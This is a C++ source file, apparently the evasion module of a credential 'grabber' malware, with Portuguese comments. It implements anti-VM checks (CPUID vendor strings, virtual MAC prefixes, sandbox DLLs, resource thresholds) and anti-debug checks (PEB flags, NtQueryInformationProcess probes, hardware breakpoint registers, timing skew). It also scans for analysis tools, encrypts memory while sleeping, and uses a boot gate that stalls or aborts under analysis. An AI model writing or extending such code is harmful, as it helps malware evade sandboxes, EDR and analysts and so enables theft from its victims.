// language: C++, file: hardening.cpp
// Anti-VM / anti-debug / sleep ofuscado.
//
// Defeats: sandbox de triagem automatica, analise em VM, debugger userland,
// sandbox que acelera Sleep.
// Catches: hypervisor com CPUID mascarado, EDR que reescreve NtDelayExecution,
// analise em hardware real.

#include "hardening.h"
#include "syscall_api.h"

#include <windows.h>
#include <winternl.h>
#include <iphlpapi.h>
#include <intrin.h>
#include <tlhelp32.h>
#include <cstdio>
#include <cstring>
#include <vector>

#include "stack_spoof_api.h"

namespace {

uint64_t g_rng = 0;
bool g_anti_vm = true;
bool g_anti_debug = true;
bool g_policy_loaded = false;

void load_policy() {
    if (g_policy_loaded) return;
    g_policy_loaded = true;
    wchar_t value[8] = {};
    if (GetEnvironmentVariableW(L"GRABBER_ANTI_VM", value, 8) > 0 &&
        wcscmp(value, L"0") == 0) {
        g_anti_vm = false;
    }
    if (GetEnvironmentVariableW(L"GRABBER_ANTI_DEBUG", value, 8) > 0 &&
        wcscmp(value, L"0") == 0) {
        g_anti_debug = false;
    }
}

uint64_t next_random() {
    if (!g_rng) {
        LARGE_INTEGER counter{};
        QueryPerformanceCounter(&counter);
        g_rng = static_cast<uint64_t>(counter.QuadPart) ^
                (static_cast<uint64_t>(GetTickCount64()) << 17) ^
                (static_cast<uint64_t>(GetCurrentProcessId()) << 33);
        if (!g_rng) g_rng = 0x9E3779B97F4A7C15ull;
    }
    g_rng ^= g_rng << 13;
    g_rng ^= g_rng >> 7;
    g_rng ^= g_rng << 17;
    return g_rng;
}

int cpuid_signal() {
    int info[4] = {};
    __cpuid(info, 1);
    const bool hypervisor = (info[2] & (1 << 31)) != 0;
    if (!hypervisor) return 0;

    int vendor[4] = {};
    __cpuid(vendor, 0x40000000);
    char name[13] = {};
    memcpy(name, &vendor[1], 4);
    memcpy(name + 4, &vendor[2], 4);
    memcpy(name + 8, &vendor[3], 4);

    static const char* known[] = {"VMwareVMware", "VBoxVBoxVBox", "KVMKVMKVM",
                                  "Microsoft Hv", "XenVMMXenVMM", "TCGTCGTCG"};
    for (const char* entry : known) {
        if (memcmp(name, entry, strlen(entry)) == 0) return 2;
    }
    return 1;
}

int mac_signal() {
    static const unsigned char prefixes[][3] = {
        {0x00, 0x05, 0x69}, {0x00, 0x0C, 0x29}, {0x00, 0x1C, 0x14},
        {0x00, 0x50, 0x56}, {0x08, 0x00, 0x27}, {0x00, 0x15, 0x5D},
        {0x52, 0x54, 0x00}, {0x00, 0x16, 0x3E}, {0x00, 0x03, 0xFF},
    };
    ULONG size = 0;
    if (GetAdaptersInfo(nullptr, &size) != ERROR_BUFFER_OVERFLOW || !size) return 0;
    std::vector<unsigned char> buffer(size);
    auto adapters = reinterpret_cast<PIP_ADAPTER_INFO>(buffer.data());
    if (GetAdaptersInfo(adapters, &size) != ERROR_SUCCESS) return 0;

    for (auto adapter = adapters; adapter; adapter = adapter->Next) {
        for (const auto& prefix : prefixes) {
            if (adapter->AddressLength >= 3 &&
                memcmp(adapter->Address, prefix, 3) == 0) {
                return 2;
            }
        }
    }
    return 0;
}

int artifact_signal() {
    wchar_t system32[MAX_PATH] = {};
    GetSystemDirectoryW(system32, MAX_PATH);
    static const wchar_t* modules[] = {
        L"sbiedll.dll", L"cmdvrt32.dll", L"SxIn.dll", L"api_log.dll",
        L"dir_watch.dll", L"vmcheck.dll", L"wpespy.dll", L"dbghelp.dll",
    };
    for (const wchar_t* name : modules) {
        std::wstring path = std::wstring(system32) + L"\\" + name;
        if (GetFileAttributesW(path.c_str()) != INVALID_FILE_ATTRIBUTES) {
            if (wcscmp(name, L"dbghelp.dll") != 0) return 1;
        }
    }
    return 0;
}

int resource_signal() {
    MEMORYSTATUSEX memory{};
    memory.dwLength = sizeof(memory);
    int score = 0;
    if (GlobalMemoryStatusEx(&memory) && memory.ullTotalPhys < 3ull * 1024 * 1024 * 1024) {
        ++score;
    }
    SYSTEM_INFO info{};
    GetSystemInfo(&info);
    if (info.dwNumberOfProcessors < 2) ++score;
    const ULONGLONG uptime = GetTickCount64();
    if (uptime < 8ull * 60 * 1000) ++score;
    return score;
}

int debug_signal() {
    int score = 0;
    const auto peb = reinterpret_cast<PEB*>(NtCurrentTeb()->ProcessEnvironmentBlock);
    if (peb) {
        if (peb->BeingDebugged) ++score;
        const auto flags = *reinterpret_cast<DWORD*>(
            reinterpret_cast<unsigned char*>(peb) + 0xBC);
        if (flags & 0x70) ++score;
    }

    const HANDLE process = GetCurrentProcess();
    ULONG_PTR debug_port = 0;
    ULONG ret = 0;
    if (sc::ready()) {
        if (sc::nt_query_info(process, 7, &debug_port, sizeof(debug_port), &ret) == 0 &&
            debug_port != 0) {
            ++score;
        }
        ULONG_PTR handle_flag = 0;
        if (sc::nt_query_info(process, 0x1E, &handle_flag, sizeof(handle_flag), &ret) == 0 &&
            handle_flag != 0) {
            ++score;
        }
        ULONG debug_flags = 0;
        if (sc::nt_query_info(process, 0x1F, &debug_flags, sizeof(debug_flags), &ret) == 0 &&
            debug_flags == 0) {
            ++score;
        }
    }

    BOOL remote = FALSE;
    if (CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote) && remote) ++score;

    // breakpoints de hardware no thread atual
    CONTEXT context{};
    context.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (GetThreadContext(GetCurrentThread(), &context)) {
        if (context.Dr0 || context.Dr1 || context.Dr2 || context.Dr3) ++score;
    }
    return score;
}

bool timing_skew() {
    LARGE_INTEGER frequency{};
    QueryPerformanceFrequency(&frequency);
    LARGE_INTEGER start{};
    QueryPerformanceCounter(&start);
    int64_t interval = -2 * 1000 * 1000;  // 2ms em unidades de 100ns
    if (sc::ready()) {
        sc::nt_delay(&interval, FALSE);
    } else {
        Sleep(2);
    }
    LARGE_INTEGER end{};
    QueryPerformanceCounter(&end);
    const double elapsed_ms =
        (end.QuadPart - start.QuadPart) * 1000.0 / static_cast<double>(frequency.QuadPart);
    return elapsed_ms > 12.0;  // 2ms virando 12ms+ = debugger pisando
}

void cipher(unsigned char* data, size_t size, uint64_t key) {
    for (size_t i = 0; i < size; ++i) {
        key ^= key << 13;
        key ^= key >> 7;
        key ^= key << 17;
        data[i] ^= static_cast<unsigned char>(key >> 24);
        data[i] = static_cast<unsigned char>((data[i] + 0x5A) & 0xFF);
    }
}

}  // namespace

bool looks_virtualized() {
    load_policy();
    if (!g_anti_vm) return false;
    return cpuid_signal() + mac_signal() + artifact_signal() + resource_signal() >= 2;
}

bool analysis_tool_running() {
    load_policy();
    if (!g_anti_debug) return false;
    static const wchar_t* tools[] = {
        L"processhacker.exe", L"procmon.exe", L"procmon64.exe", L"procexp.exe",
        L"procexp64.exe", L"x64dbg.exe", L"x32dbg.exe", L"ida64.exe", L"ida.exe",
        L"wireshark.exe", L"ollydbg.exe", L"dnspy.exe", L"fiddler.exe",
        L"tcpview.exe", L"autoruns.exe", L"autoruns64.exe", L"pe-bear.exe",
        L"processhacker2.exe", L"scylla.exe", L"cheatengine.exe",
    };
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32W entry = {};
    entry.dwSize = sizeof(entry);
    bool found = false;
    if (Process32FirstW(snapshot, &entry)) {
        do {
            for (const wchar_t* tool : tools) {
                if (_wcsicmp(entry.szExeFile, tool) == 0) {
                    found = true;
                    break;
                }
            }
            if (found) break;
        } while (Process32NextW(snapshot, &entry));
    }
    CloseHandle(snapshot);
    return found;
}

bool looks_debugged() {
    load_policy();
    if (!g_anti_debug) return false;
    // Timing sozinho da falso positivo em maquina ocupada: exige sinal real.
    return debug_signal() >= 2;
}

int analysis_signals() {
    load_policy();
    int score = 0;
    if (g_anti_vm) {
        score += cpuid_signal() + mac_signal() + artifact_signal() + resource_signal();
    }
    if (g_anti_debug) {
        score += debug_signal() + (timing_skew() ? 1 : 0);
    }
    return score;
}

void hardening_set_policy(bool anti_vm, bool anti_debug) {
    g_anti_vm = anti_vm;
    g_anti_debug = anti_debug;
    g_policy_loaded = true;
}

bool hardening_anti_vm() {
    load_policy();
    return g_anti_vm;
}

bool hardening_anti_debug() {
    load_policy();
    return g_anti_debug;
}

bool sleep_masked(uint64_t milliseconds, bool alertable) {
    if (!milliseconds) return true;

    LARGE_INTEGER frequency{};
    QueryPerformanceFrequency(&frequency);
    LARGE_INTEGER start{};
    QueryPerformanceCounter(&start);

    uint64_t remaining = milliseconds;
    while (remaining > 0) {
        const uint64_t slice = remaining > 2400 ? 900 + (next_random() % 1500) : remaining;
        int64_t interval = -static_cast<int64_t>(slice) * 10000;
        if (!sc::ready() || sc::nt_delay(&interval, alertable ? TRUE : FALSE) < 0) {
            Sleep(static_cast<DWORD>(slice));
        }
        remaining -= slice;
        if (remaining > 0 && (next_random() & 0x3F) == 0) {
            Sleep(static_cast<DWORD>(next_random() % 40));
        }
    }

    LARGE_INTEGER end{};
    QueryPerformanceCounter(&end);
    const uint64_t elapsed_ms = static_cast<uint64_t>(
        (end.QuadPart - start.QuadPart) * 1000.0 /
        static_cast<double>(frequency.QuadPart));

    // se o relogio andou muito menos que o pedido, o sleep foi acelerado
    return elapsed_ms + 40 >= milliseconds;
}

void mask_region(void* data, size_t size, uint64_t milliseconds) {
    if (!data || !size) return;
    const uint64_t key = next_random() | 1;
    cipher(static_cast<unsigned char*>(data), size, key);
    sleep_masked(milliseconds);
    cipher(static_cast<unsigned char*>(data), size, key);
}

uint64_t jitter(uint64_t base_ms, int percent) {
    if (!percent) return base_ms;
    const int64_t spread = static_cast<int64_t>(base_ms) * percent / 100;
    if (spread <= 0) return base_ms;
    const int64_t offset = static_cast<int64_t>(next_random() % (2ull * spread + 1)) - spread;
    const int64_t result = static_cast<int64_t>(base_ms) + offset;
    return result > 0 ? static_cast<uint64_t>(result) : base_ms;
}

bool hardening_boot_gate() {
    load_policy();
    if (!g_anti_vm && !g_anti_debug) return true;
    // Ferramenta de analise aberta na maquina: nao aborta (pode ser um tecnico
    // legitimo), mas some por um tempo para frustrar sandbox com timeout.
    if (analysis_tool_running()) {
        sleep_masked(jitter(22'000, 35));
    }

    const int signals = analysis_signals();
    if (signals >= 3) {
        sleep_masked(jitter(25'000, 40));
        return false;
    }
    if (signals == 2) {
        sleep_masked(jitter(9'000, 30));
    }
    if (signals == 1) {
        sleep_masked(jitter(3'000, 50));
    }
    if (looks_debugged()) return false;
    return true;
}
